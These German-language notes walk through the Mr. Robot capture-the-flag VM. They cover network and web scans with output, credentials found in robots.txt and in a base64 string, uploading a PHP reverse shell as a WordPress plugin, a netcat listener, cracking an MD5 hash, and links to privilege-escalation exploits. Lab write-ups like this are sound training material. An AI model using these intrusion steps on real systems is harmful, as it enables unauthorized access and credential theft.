### Mr. Robot Virtual Machine

## Nach ip Geräten im netz suchen
`netdiscover -r 10.10.1.0/24` 

Mr. Robot -> 10.10.1.3

## Ports scannen

`nmap 10.10.1.3` 
  
Sollten Http(80) und Https(443) ports offen sein

Urls checken

`nmap 10.10.1.3 --script=http-enum`

Ergebnis: 

```Starting Nmap 7.92 ( https://nmap.org ) at 2022-05-04 04:05 EDT
Nmap scan report for 10.10.1.3
Host is up (0.00084s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT    STATE  SERVICE
22/tcp  closed ssh
80/tcp  open   http
| http-enum: 
|   /admin/: Possible admin folder
|   /admin/index.html: Possible admin folder
|   /wp-login.php: Possible admin folder
|   /robots.txt: Robots file
|   /feed/: Wordpress version: 4.3.1
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|   /readme.html: Interesting, a readme.
|   /0/: Potentially interesting folder
|_  /image/: Potentially interesting folder
443/tcp open   https
| http-enum: 
|   /admin/: Possible admin folder
|   /admin/index.html: Possible admin folder
|   /wp-login.php: Possible admin folder
|   /robots.txt: Robots file
|   /feed/: Wordpress version: 4.3.1
|   /wp-includes/images/rss.png: Wordpress version 2.2 found.
|   /wp-includes/js/jquery/suggest.js: Wordpress version 2.5 found.
|   /wp-includes/images/blank.gif: Wordpress version 2.6 found.
|   /wp-includes/js/comment-reply.js: Wordpress version 2.7 found.
|   /wp-login.php: Wordpress login page.
|   /wp-admin/upgrade.php: Wordpress login page.
|   /readme.html: Interesting, a readme.
|   /0/: Potentially interesting folder
|_  /image/: Potentially interesting folder
MAC Address: 08:00:27:49:F1:15 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 98.58 seconds
```

## Interssanten seiten

* 10.10.1.3/robots.txt
> User-agent: *\
> fsocity.dic\
> key-1-of-3.txt

* 10.10.1.3/wp-login.php
> Anmelde seite

* 10.10.1.3/key-1-of-3.txt
> 073403c8a58a1f80d943455fb30724b9\
> Via `wget http://10.10.1.3/key-1-of-3.txt` Gefundenen key speichern/herrunterladen

* 10.10.1.3/fsocity.dic
> Lädt File mit Vielen Wörtern Herunter für z.b. eine Brute Force Attacke

## Weiter Suchen

Befehl
`nikto -host  10.10.1.3`

```
- Nikto v2.1.6
---------------------------------------------------------------------------
+ Target IP:          10.10.1.3
+ Target Hostname:    10.10.1.3
+ Target Port:        80
+ Start Time:         2022-05-05 04:08:36 (GMT-4)
---------------------------------------------------------------------------
+ Server: Apache
+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
+ Retrieved x-powered-by header: PHP/5.5.29
+ No CGI Directories found (use '-C all' to force check all possible dirs)
+ Uncommon header 'tcn' found, with contents: list
+ Apache mod_negotiation is enabled with MultiViews, which allows attackers to easily brute force file names. See http://www.wisec.it/sectou.php?id=4698ebdc59d15. The following alternatives for 'index' were found: index.html, index.php
+ OSVDB-3092: /admin/: This might be interesting...
+ OSVDB-3092: /readme: This might be interesting...
+ Uncommon header 'link' found, with contents: <http://10.10.1.3/?p=23>; rel=shortlink
+ /wp-links-opml.php: This WordPress script reveals the installed version.
+ OSVDB-3092: /license.txt: License file found may identify site software.
+ /admin/index.html: Admin login page/section found.
+ Cookie wordpress_test_cookie created without the httponly flag
+ /wp-login/: Admin login page/section found.
+ /wordpress: A Wordpress installation was found.
+ /wp-admin/wp-login.php: Wordpress login found
+ /wordpresswp-admin/wp-login.php: Wordpress login found
+ /blog/wp-login.php: Wordpress login found
+ /wp-login.php: Wordpress login found
+ /wordpresswp-login.php: Wordpress login found
+ 7889 requests: 0 error(s) and 19 item(s) reported on remote host
+ End Time:           2022-05-05 04:11:30 (GMT-4) (174 seconds)
---------------------------------------------------------------------------
+ 1 host(s) tested
```

* 10.10.1.3/license.txt
> sus\
> Am ende ZWxsaW90OkVSMjgtMDY1Mgo= \
> Padding verrät Base64 Codierung \

`echo ZWxsaW90OkVSMjgtMDY1Mgo= | base64 -d`

> elliot:ER28-0652
Username passwort?

Anmelde test ergibt das man sich anmelden kann

## In Wordpress

Zweiter User, ohne mehr rechte

remote Shell implementation?

costom php plugin mit remote shell uploaden

 `nc -v -n -l -p 1234`
für bessere Shell
`uname -a; w; id; /bin/bash -i
`

https://pentestmonkey.net/tools/web-shells/php-reverse-shell

https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php

https://stackoverflow.com/questions/48940362/how-to-upload-totally-custom-php-web-files-into-wordpress

https://github.com/lukechilds/reverse-shell

shell_exec('ls -lart');

## in der Shell

in /home/robot/key-2-of-3.txt
>der 2te key aber ohne zugriff

in /home/robot/password.raw-md5

md5 hash gefunden
> robot:c3fcd3d76192e4007dfb496cca67e13b \
> löst sich auf zu abcdefghijklmnopqrstuvwxyz
https://md5hashing.netabcdefghijklmnopqrstuvwxyz/hash/md5/c3fcd3d76192e4007dfb496cca67e13b

su BENUTZERNAME

https://www.exploit-db.com/exploits/44299
https://www.youtube.com/watch?v=jHJd-5NvWlQ&ab_channel=VitalyNikolenko
https://github.com/mzet-/linux-exploit-suggester

dirty pipe exploit?
https://dirtypipe.cm4all.com/
https://haxx.in/files/dirtypipez.c